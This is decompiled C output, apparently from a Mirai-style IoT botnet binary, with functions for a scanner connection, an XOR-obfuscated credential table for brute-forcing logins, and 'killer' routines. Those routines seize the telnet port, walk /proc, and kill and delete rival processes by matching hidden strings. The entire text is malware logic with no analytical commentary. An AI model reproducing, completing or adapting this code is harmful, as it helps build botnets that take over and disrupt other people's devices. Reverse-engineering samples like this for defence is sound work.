    *(undefined4 *)(param_1 + 0x18) = 0;
    util_zero(param_1 + 0x1c,0x100);
    iVar1 = *(int *)(param_1 + 4);
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_24.sa_data._2_4_ = *(undefined4 *)(param_1 + 0x10);
    *(undefined4 *)(param_1 + 8) = fake_time;
    *(undefined4 *)(param_1 + 0xc) = 1;
    local_24.sa_data._0_2_ = *(undefined2 *)(param_1 + 0x14);
    local_24.sa_family = 2;
    connect(*(int *)(param_1 + 4),&local_24,0x10);
  }
  if (local_14 == *DAT_00019194) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: add_auth_entry @ 00019198
// ---------------------------------------------------------

void add_auth_entry(undefined4 param_1,undefined4 param_2,short param_3)

{
  int iVar1;
  void *pvVar2;
  void *pvVar3;
  uint uVar4;
  uint *puVar5;
  int iVar6;
  uint *puVar7;
  uint uVar8;
  int iVar9;
  uint *puVar10;
  
  pvVar3 = realloc(auth_table,(auth_table_len + 1) * 0x10);
  iVar1 = auth_table_len;
  auth_table = pvVar3;
  uVar4 = util_strlen(param_1);
  puVar5 = (uint *)malloc(uVar4 + 1);
  util_memcpy(puVar5,param_1,uVar4 + 1);
  if (0 < (int)uVar4) {
    if (uVar4 - 1 < 3) {
      uVar8 = 0;
    }
    else {
      puVar10 = puVar5;
      do {
        puVar7 = puVar10 + 1;
        *puVar10 = *puVar10 ^ 0x22222222;
        puVar10 = puVar7;
      } while (puVar7 != (uint *)((int)puVar5 + (uVar4 & 0xfffffffc)));
      uVar8 = uVar4 & 0xfffffffc;
      if (uVar4 == uVar8) goto LAB_00019278;
    }
    *(byte *)((int)puVar5 + uVar8) = *(byte *)((int)puVar5 + uVar8) ^ 0x22;
    iVar6 = uVar8 + 1;
    if (iVar6 < (int)uVar4) {
      iVar9 = uVar8 + 2;
      *(byte *)((int)puVar5 + iVar6) = *(byte *)((int)puVar5 + iVar6) ^ 0x22;
      if (iVar9 < (int)uVar4) {
        *(byte *)((int)puVar5 + iVar9) = *(byte *)((int)puVar5 + iVar9) ^ 0x22;
      }
    }
  }
LAB_00019278:
  *(uint **)((int)pvVar3 + iVar1 * 0x10) = puVar5;
  pvVar3 = auth_table;
  iVar1 = auth_table_len;
  *(char *)((int)auth_table + auth_table_len * 0x10 + 0xc) = (char)uVar4;
  uVar4 = util_strlen(param_2);
  puVar5 = (uint *)malloc(uVar4 + 1);
  util_memcpy(puVar5,param_2,uVar4 + 1);
  if (0 < (int)uVar4) {
    if (uVar4 - 1 < 3) {
      uVar8 = 0;
    }
    else {
      puVar10 = puVar5;
      do {
        puVar7 = puVar10 + 1;
        *puVar10 = *puVar10 ^ 0x22222222;
        puVar10 = puVar7;
      } while (puVar7 != (uint *)((int)puVar5 + (uVar4 & 0xfffffffc)));
      uVar8 = uVar4 & 0xfffffffc;
      if (uVar4 == uVar8) goto LAB_00019330;
    }
    *(byte *)((int)puVar5 + uVar8) = *(byte *)((int)puVar5 + uVar8) ^ 0x22;
    iVar6 = uVar8 + 1;
    if (iVar6 < (int)uVar4) {
      iVar9 = uVar8 + 2;
      *(byte *)((int)puVar5 + iVar6) = *(byte *)((int)puVar5 + iVar6) ^ 0x22;
      if (iVar9 < (int)uVar4) {
        *(byte *)((int)puVar5 + iVar9) = *(byte *)((int)puVar5 + iVar9) ^ 0x22;
      }
    }
  }
LAB_00019330:
  pvVar2 = auth_table;
  iVar6 = auth_table_len;
  *(uint **)((int)pvVar3 + iVar1 * 0x10 + 4) = puVar5;
  iVar1 = auth_table_len * 0x10;
  auth_table_len = auth_table_len + 1;
  *(short *)((int)pvVar2 + iVar1 + 8) = auth_table_max_weight;
  *(char *)((int)pvVar2 + iVar6 * 0x10 + 0xd) = (char)uVar4;
  *(short *)((int)pvVar2 + iVar6 * 0x10 + 10) = auth_table_max_weight + param_3;
  auth_table_max_weight = auth_table_max_weight + param_3;
  return;
}

// ---------------------------------------------------------
// Function: recv_strip_null @ 00019378
// ---------------------------------------------------------

void recv_strip_null(int param_1,void *param_2,size_t param_3,int param_4)

{
  ssize_t sVar1;
  char *pcVar2;
  char *pcVar3;
  
  sVar1 = recv(param_1,param_2,param_3,param_4);
  if (sVar1 < 1) {
    return;
  }
  pcVar2 = (char *)((int)param_2 + -1);
  pcVar3 = pcVar2 + sVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar3 != pcVar2);
  return;
}

// ---------------------------------------------------------
// Function: killer_init @ 00018188
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: ram */

void killer_init(void)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  __pid_t _Var4;
  int iVar5;
  int iVar6;
  ssize_t sVar7;
  DIR *__dirp;
  dirent *pdVar8;
  long __pid;
  int iVar9;
  int iVar10;
  int iVar11;
  time_t tVar12;
  char *extraout_r2;
  int iVar13;
  char *pcVar14;
  char *pcVar15;
  uint uVar16;
  char *pcVar17;
  long lVar18;
  int local_20e4;
  time_t local_20e0;
  int local_20d0;
  int local_20cc;
  int local_20c8;
  int local_20c4;
  int local_20c0;
  sockaddr local_20bc;
  char acStack_20ac [64];
  undefined1 auStack_206c [64];
  char acStack_202c [4096];
  char acStack_102c [4096];
  int local_2c;
  
  local_2c = *DAT_000188a4;
  local_20e0 = time((time_t *)0x0);
  killer_pid = fork();
  uVar16 = (uint)(0 < killer_pid || killer_pid == -1);
  if (uVar16 == 0) {
    local_20bc.sa_family = 2;
    local_20bc.sa_data._2_4_ = uVar16;
    killer_kill_by_port(0x1700);
    local_20bc.sa_data[0] = '\0';
    local_20bc.sa_data[1] = '\x17';
    iVar2 = socket(2,1,0);
    if (iVar2 != -1) {
      bind(iVar2,&local_20bc,0x10);
      listen(iVar2,1);
    }
    sleep(5);
    killer_realpath = (char *)malloc(0x1000);
    *killer_realpath = '\0';
    killer_realpath_len = 0;
    table_unlock_val(6);
    table_unlock_val(7);
    uVar3 = table_retrieve_val(6,0);
    iVar2 = util_strcpy(acStack_102c,uVar3);
    pcVar17 = acStack_102c + iVar2;
    _Var4 = getpid();
    uVar3 = util_itoa(_Var4,10,acStack_202c);
    iVar2 = util_strcpy(pcVar17,uVar3);
    uVar3 = table_retrieve_val(7,0);
    iVar5 = util_strcpy(pcVar17 + iVar2,uVar3);
    iVar6 = open(acStack_102c,0);
    if (iVar6 != -1) {
      close(iVar6);
      table_lock_val(6);
      table_lock_val(7);
      sVar7 = readlink(acStack_102c,killer_realpath,0xfff);
      pcVar14 = extraout_r2;
      if (sVar7 != -1) {
        pcVar14 = killer_realpath;
      }
      lVar18 = 400;
      if (sVar7 != -1) {
        pcVar14[sVar7] = '\0';
      }
      local_20e4 = 0;
      util_zero(acStack_102c,pcVar17 + iVar2 + (iVar5 - (int)acStack_102c));
      while( true ) {
        table_unlock_val(6);
        pcVar17 = (char *)table_retrieve_val(6,0);
        __dirp = opendir(pcVar17);
        if (__dirp == (DIR *)0x0) break;
        table_lock_val(6);
        __pid = lVar18;
LAB_000183ac:
        pdVar8 = readdir(__dirp);
        lVar18 = __pid;
        if (pdVar8 != (dirent *)0x0) {
LAB_000183bc:
          __pid = lVar18;
          if ((byte)pdVar8->d_name[0] - 0x30 < 10) {
            pcVar17 = pdVar8->d_name;
            local_20e4 = local_20e4 + 1;
            __pid = strtol(pcVar17,(char **)0x0,10);
            if (__pid <= lVar18) {
              tVar12 = time((time_t *)0x0);
              if (tVar12 - local_20e0 < 0x259) {
                bVar1 = 400 < __pid;
                __pid = lVar18;
                if ((bVar1) &&
                   (((uint)(local_20e4 * -0x33333333) >> 1 | local_20e4 * -0x80000000) < 0x1999999a)
                   ) goto LAB_000186c4;
              }
              else {
                __pid = 400;
              }
              goto LAB_000183ac;
            }
            local_20e0 = time((time_t *)0x0);
            table_unlock_val(6);
            table_unlock_val(7);
            uVar3 = table_retrieve_val(6,0);
            iVar2 = util_strcpy(acStack_20ac,uVar3);
            iVar5 = util_strcpy(acStack_20ac + iVar2,pcVar17);
            uVar3 = table_retrieve_val(7,0);
            util_strcpy(acStack_20ac + iVar2 + iVar5,uVar3);
            uVar3 = table_retrieve_val(6,0);
            iVar2 = util_strcpy(auStack_206c,uVar3);
            iVar5 = util_strcpy(auStack_206c + iVar2,pcVar17);
            uVar3 = table_retrieve_val(0xb,0);
            util_strcpy(auStack_206c + iVar2 + iVar5,uVar3);
            table_lock_val(6);
            table_lock_val(7);
            sVar7 = readlink(acStack_20ac,acStack_202c,0xfff);
            if (sVar7 != -1) {
              acStack_202c[sVar7] = '\0';
              table_unlock_val(10);
              uVar3 = table_retrieve_val(10,0);
              iVar2 = util_stristr(acStack_202c,sVar7 + -1,uVar3);
              if (iVar2 != -1) {
                unlink(acStack_202c);
                kill(__pid,9);
              }
              table_lock_val(10);
              _Var4 = getpid();
              if (((_Var4 == __pid) || (_Var4 = getppid(), _Var4 == __pid)) ||
                 (iVar2 = util_strcmp(acStack_202c,killer_realpath), iVar2 != 0)) goto LAB_000183ac;
              iVar2 = open(acStack_202c,0);
              if (iVar2 == -1) {
                kill(__pid,9);
              }
              close(iVar2);
            }
            iVar2 = open(acStack_20ac,0);
            if (iVar2 != -1) {
              table_unlock_val(0xc);
              table_unlock_val(0xd);
              table_unlock_val(0xe);
              table_unlock_val(0xf);
              table_unlock_val(0x10);
              iVar5 = table_retrieve_val(0xc,&local_20d0);
              iVar6 = table_retrieve_val(0xd,&local_20cc);
              iVar9 = table_retrieve_val(0xe,&local_20c8);
              iVar10 = table_retrieve_val(0xf,&local_20c4);
              iVar11 = table_retrieve_val(0x10,&local_20c0);
              while (sVar7 = read(iVar2,acStack_102c,0x1000), 0 < sVar7) {
                if (local_20d0 <= sVar7) {
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    pcVar14 = pcVar17 + 1;
                    if (*pcVar17 == *(char *)(iVar5 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20d0 == iVar13) goto LAB_0001866c;
                    }
                    else {
                      iVar13 = 0;
                    }
                    pcVar17 = pcVar14;
                  } while (pcVar14 != acStack_102c + sVar7);
                }
                if (local_20cc <= sVar7) {
                  pcVar14 = acStack_102c + sVar7;
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    while (pcVar15 = pcVar17 + 1, *pcVar17 == *(char *)(iVar6 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20cc == iVar13) goto LAB_0001866c;
                      pcVar17 = pcVar15;
                      if (pcVar15 == pcVar14) goto LAB_00018734;
                    }
                    iVar13 = 0;
                    pcVar17 = pcVar15;
                  } while (pcVar15 != pcVar14);
                }
LAB_00018734:
                if (local_20c8 <= sVar7) {
                  pcVar14 = acStack_102c + sVar7;
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    while (pcVar15 = pcVar17 + 1, *pcVar17 == *(char *)(iVar9 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20c8 == iVar13) goto LAB_0001866c;
                      pcVar17 = pcVar15;
                      if (pcVar15 == pcVar14) goto LAB_00018780;
                    }
                    iVar13 = 0;
                    pcVar17 = pcVar15;
                  } while (pcVar15 != pcVar14);
                }
LAB_00018780:
                if (local_20c4 <= sVar7) {
                  pcVar14 = acStack_102c + sVar7;
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    while (pcVar15 = pcVar17 + 1, *pcVar17 == *(char *)(iVar10 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20c4 == iVar13) goto LAB_0001866c;
                      pcVar17 = pcVar15;
                      if (pcVar14 == pcVar15) goto LAB_000187cc;
                    }
                    iVar13 = 0;
                    pcVar17 = pcVar15;
                  } while (pcVar14 != pcVar15);
                }
LAB_000187cc:
                if (local_20c0 <= sVar7) {
                  iVar13 = 0;
                  pcVar17 = acStack_102c;
                  do {
                    pcVar14 = pcVar17 + 1;
                    if (*pcVar17 == *(char *)(iVar11 + iVar13)) {
                      iVar13 = iVar13 + 1;
                      if (local_20c0 == iVar13) goto LAB_0001866c;
                    }
                    else {
                      iVar13 = 0;
                    }
                    pcVar17 = pcVar14;
                  } while (acStack_102c + sVar7 != pcVar14);
                }
              }
              table_lock_val(0xc);
              table_lock_val(0xd);
              table_lock_val(0xe);
              table_lock_val(0xf);
              table_lock_val(0x10);
              close(iVar2);
            }
            goto LAB_000186a8;
          }
          goto LAB_000183ac;
        }
LAB_000186dc:
        closedir(__dirp);
      }
    }
  }
  if (local_2c != *DAT_000188a4) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
LAB_0001866c:
  table_lock_val(0xc);
  table_lock_val(0xd);
  table_lock_val(0xe);
  table_lock_val(0xf);
  table_lock_val(0x10);
  close(iVar2);
  kill(__pid,9);
LAB_000186a8:
  util_zero(acStack_20ac,0x40);
  util_zero(auStack_206c,0x40);
  lVar18 = __pid;
LAB_000186c4:
  sleep(1);
  pdVar8 = readdir(__dirp);
  if (pdVar8 == (dirent *)0x0) goto LAB_000186dc;
  goto LAB_000183bc;
}

// ---------------------------------------------------------
// Function: killer_kill @ 00017be0
// ---------------------------------------------------------

void killer_kill(void)

{
  kill(killer_pid,9);
  return;
}

// ---------------------------------------------------------
// Function: killer_kill_by_port @ 00017bf4
// ---------------------------------------------------------

int killer_kill_by_port(uint param_1)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  char *pcVar7;
  DIR *__dirp;
  dirent *pdVar8;
  ssize_t sVar9;
  DIR *__dirp_00;
  __pid_t __pid;
  bool bVar10;
  int iVar11;
  uint uVar12;
  int iVar13;
  byte *pbVar14;
  undefined4 *local_2254;
  undefined4 local_2250;
  undefined4 local_224c;
  undefined4 local_2248;
  undefined4 local_2244;
  undefined2 local_2240;
  undefined2 local_223e;
  undefined1 local_223c;
  undefined4 local_2230;
  undefined1 local_222c [512];
  char local_202c [4096];
  char local_102c [4096];
  int local_2c;
  
  local_202c[0] = '\0';
  local_202c[1] = '\0';
  local_202c[2] = '\0';
  local_202c[3] = '\0';
  local_2c = *DAT_00018184;
  memset(local_202c + 4,0,0xffc);
  local_102c[0] = '\0';
  local_102c[1] = '\0';
  local_102c[2] = '\0';
  local_102c[3] = '\0';
  memset(local_102c + 4,0,0xffc);
  local_2230 = 0;
  memset(local_222c,0,0x1fd);
  local_2250 = 0;
  local_224c = 0;
  local_2248 = 0;
  local_2244 = 0;
  util_itoa((param_1 & 0xff) << 8 | param_1 >> 8 & 0xff,0x10,&local_2240);
  iVar4 = util_strlen(&local_2240);
  if (iVar4 == 2) {
    local_223c = 0;
    local_223e = local_2240;
    local_2240 = 0x3030;
  }
  table_unlock_val(6);
  table_unlock_val(7);
  table_unlock_val(9);
  iVar4 = open("/proc/net/tcp",0);
  if (iVar4 == -1) {
    iVar4 = 0;
  }
  else {
LAB_00017cec:
    do {
      do {
        do {
          do {
            iVar5 = util_fdgets(&local_2230,0x200,iVar4);
            if (iVar5 == 0) goto LAB_00017e64;
            uVar12 = local_2230 & 0xff;
            if (uVar12 == 0 || uVar12 == 0x3a) {
              iVar5 = 0;
            }
            else {
              pbVar14 = (byte *)&local_2230;
              iVar5 = 0;
              do {
                pbVar14 = pbVar14 + 1;
                uVar12 = (uint)*pbVar14;
                iVar5 = iVar5 + 1;
              } while (uVar12 != 0 && uVar12 != 0x3a);
            }
          } while (uVar12 == 0);
          iVar11 = iVar5 + 2;
          if ((local_222c[iVar5 + -2] & 0xdf) != 0) {
            pbVar14 = local_222c + iVar5 + -2;
            do {
              pbVar14 = pbVar14 + 1;
              iVar11 = iVar11 + 1;
            } while ((*pbVar14 & 0xdf) != 0);
          }
          local_222c[iVar11 + -4] = 0;
          uVar6 = util_strlen(local_222c + iVar5 + -2);
          iVar5 = util_stristr(local_222c + iVar5 + -2,uVar6,&local_2240);
        } while (iVar5 == -1);
        bVar10 = false;
        iVar5 = iVar11 + 1;
        pbVar14 = local_222c + iVar11 + -2;
        bVar2 = false;
        iVar11 = 0;
        do {
          bVar1 = *pbVar14;
          iVar13 = iVar5;
          while( true ) {
            iVar5 = iVar13 + 1;
            if (bVar1 == 0) {
              if (bVar10) goto LAB_00017e28;
              goto LAB_00017cec;
            }
            pbVar14 = pbVar14 + 1;
            if (bVar1 == 9 || bVar1 == 0x20) break;
            bVar3 = false;
            if ((!bVar2) || (iVar11 = iVar11 + 1, bVar2 = bVar3, iVar11 != 1)) goto LAB_00017df4;
            bVar1 = *pbVar14;
            iVar13 = iVar5;
            if (*pbVar14 == 0x41) {
              bVar10 = true;
            }
          }
          bVar2 = true;
LAB_00017df4:
        } while (iVar11 != 7);
      } while (!bVar10);
      if ((bVar1 & 0xdf) != 0) {
        pbVar14 = local_222c + iVar13 + -3;
        do {
          pbVar14 = pbVar14 + 1;
          iVar5 = iVar5 + 1;
        } while ((*pbVar14 & 0xdf) != 0);
      }
LAB_00017e28:
      local_222c[iVar5 + -4] = 0;
      iVar5 = util_strlen(local_222c + iVar13 + -3);
    } while (0xf < iVar5);
    util_strcpy(&local_2250,local_222c + iVar13 + -3);
LAB_00017e64:
    local_2254 = &local_2250;
    close(iVar4);
    iVar4 = util_strlen(local_2254);
    if (iVar4 != 0) {
      pcVar7 = (char *)table_retrieve_val(6,0);
      __dirp = opendir(pcVar7);
      if (__dirp == (DIR *)0x0) {
        iVar4 = 0;
      }
      else {
        iVar4 = 0;
LAB_00017ea0:
        pdVar8 = readdir(__dirp);
        if (pdVar8 != (dirent *)0x0) {
          while( true ) {
            if (iVar4 != 0) {
              iVar4 = 1;
              goto LAB_000180c8;
            }
            if (9 < (byte)pdVar8->d_name[0] - 0x30) break;
            uVar6 = table_retrieve_val(6,0);
            pcVar7 = pdVar8->d_name;
            util_strcpy(local_202c,uVar6);
            iVar5 = util_strlen(local_202c);
            util_strcpy(local_202c + iVar5,pcVar7);
            iVar5 = util_strlen(local_202c);
            uVar6 = table_retrieve_val(7,0);
            util_strcpy(local_202c + iVar5,uVar6);
            sVar9 = readlink(local_202c,local_102c,0x1000);
            if (sVar9 == -1) break;
            uVar6 = table_retrieve_val(6,0);
            util_strcpy(local_202c,uVar6);
            iVar5 = util_strlen(local_202c);
            util_strcpy(local_202c + iVar5,pcVar7);
            iVar5 = util_strlen(local_202c);
            uVar6 = table_retrieve_val(9,0);
            util_strcpy(local_202c + iVar5,uVar6);
            __dirp_00 = opendir(local_202c);
            if (__dirp_00 == (DIR *)0x0) break;
LAB_00017fa0:
            pdVar8 = readdir(__dirp_00);
            if (pdVar8 != (dirent *)0x0) {
              while( true ) {
                if (iVar4 != 0) goto LAB_000180ac;
                util_zero(local_102c,0x1000);
                uVar6 = table_retrieve_val(6,0);
                util_strcpy(local_202c,uVar6);
                iVar5 = util_strlen(local_202c);
                util_strcpy(local_202c + iVar5,pcVar7);
                iVar5 = util_strlen(local_202c);
                uVar6 = table_retrieve_val(9,0);
                util_strcpy(local_202c + iVar5,uVar6);
                iVar5 = util_strlen(local_202c);
                util_strcpy(local_202c + iVar5,&DAT_000801cc);
                iVar5 = util_strlen(local_202c);
                util_strcpy(local_202c + iVar5,pdVar8->d_name);
                sVar9 = readlink(local_202c,local_102c,0x1000);
                if (sVar9 == -1) break;
                uVar6 = util_strlen(local_102c);
                iVar5 = util_stristr(local_102c,uVar6,local_2254);
                if (iVar5 == -1) break;
                __pid = util_atoi(pcVar7,10);
                kill(__pid,9);
                pdVar8 = readdir(__dirp_00);
                iVar4 = 1;
                if (pdVar8 == (dirent *)0x0) goto LAB_000180ac;
              }
              goto LAB_00017fa0;
            }
LAB_000180ac:
            closedir(__dirp_00);
            pdVar8 = readdir(__dirp);
            if (pdVar8 == (dirent *)0x0) goto LAB_000180c8;
          }
          goto LAB_00017ea0;
        }
LAB_000180c8:
        closedir(__dirp);
      }
      sleep(1);
    }
    table_lock_val(6);
    table_lock_val(7);
    table_lock_val(9);
  }
  if (local_2c == *DAT_00018184) {
    return iVar4;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

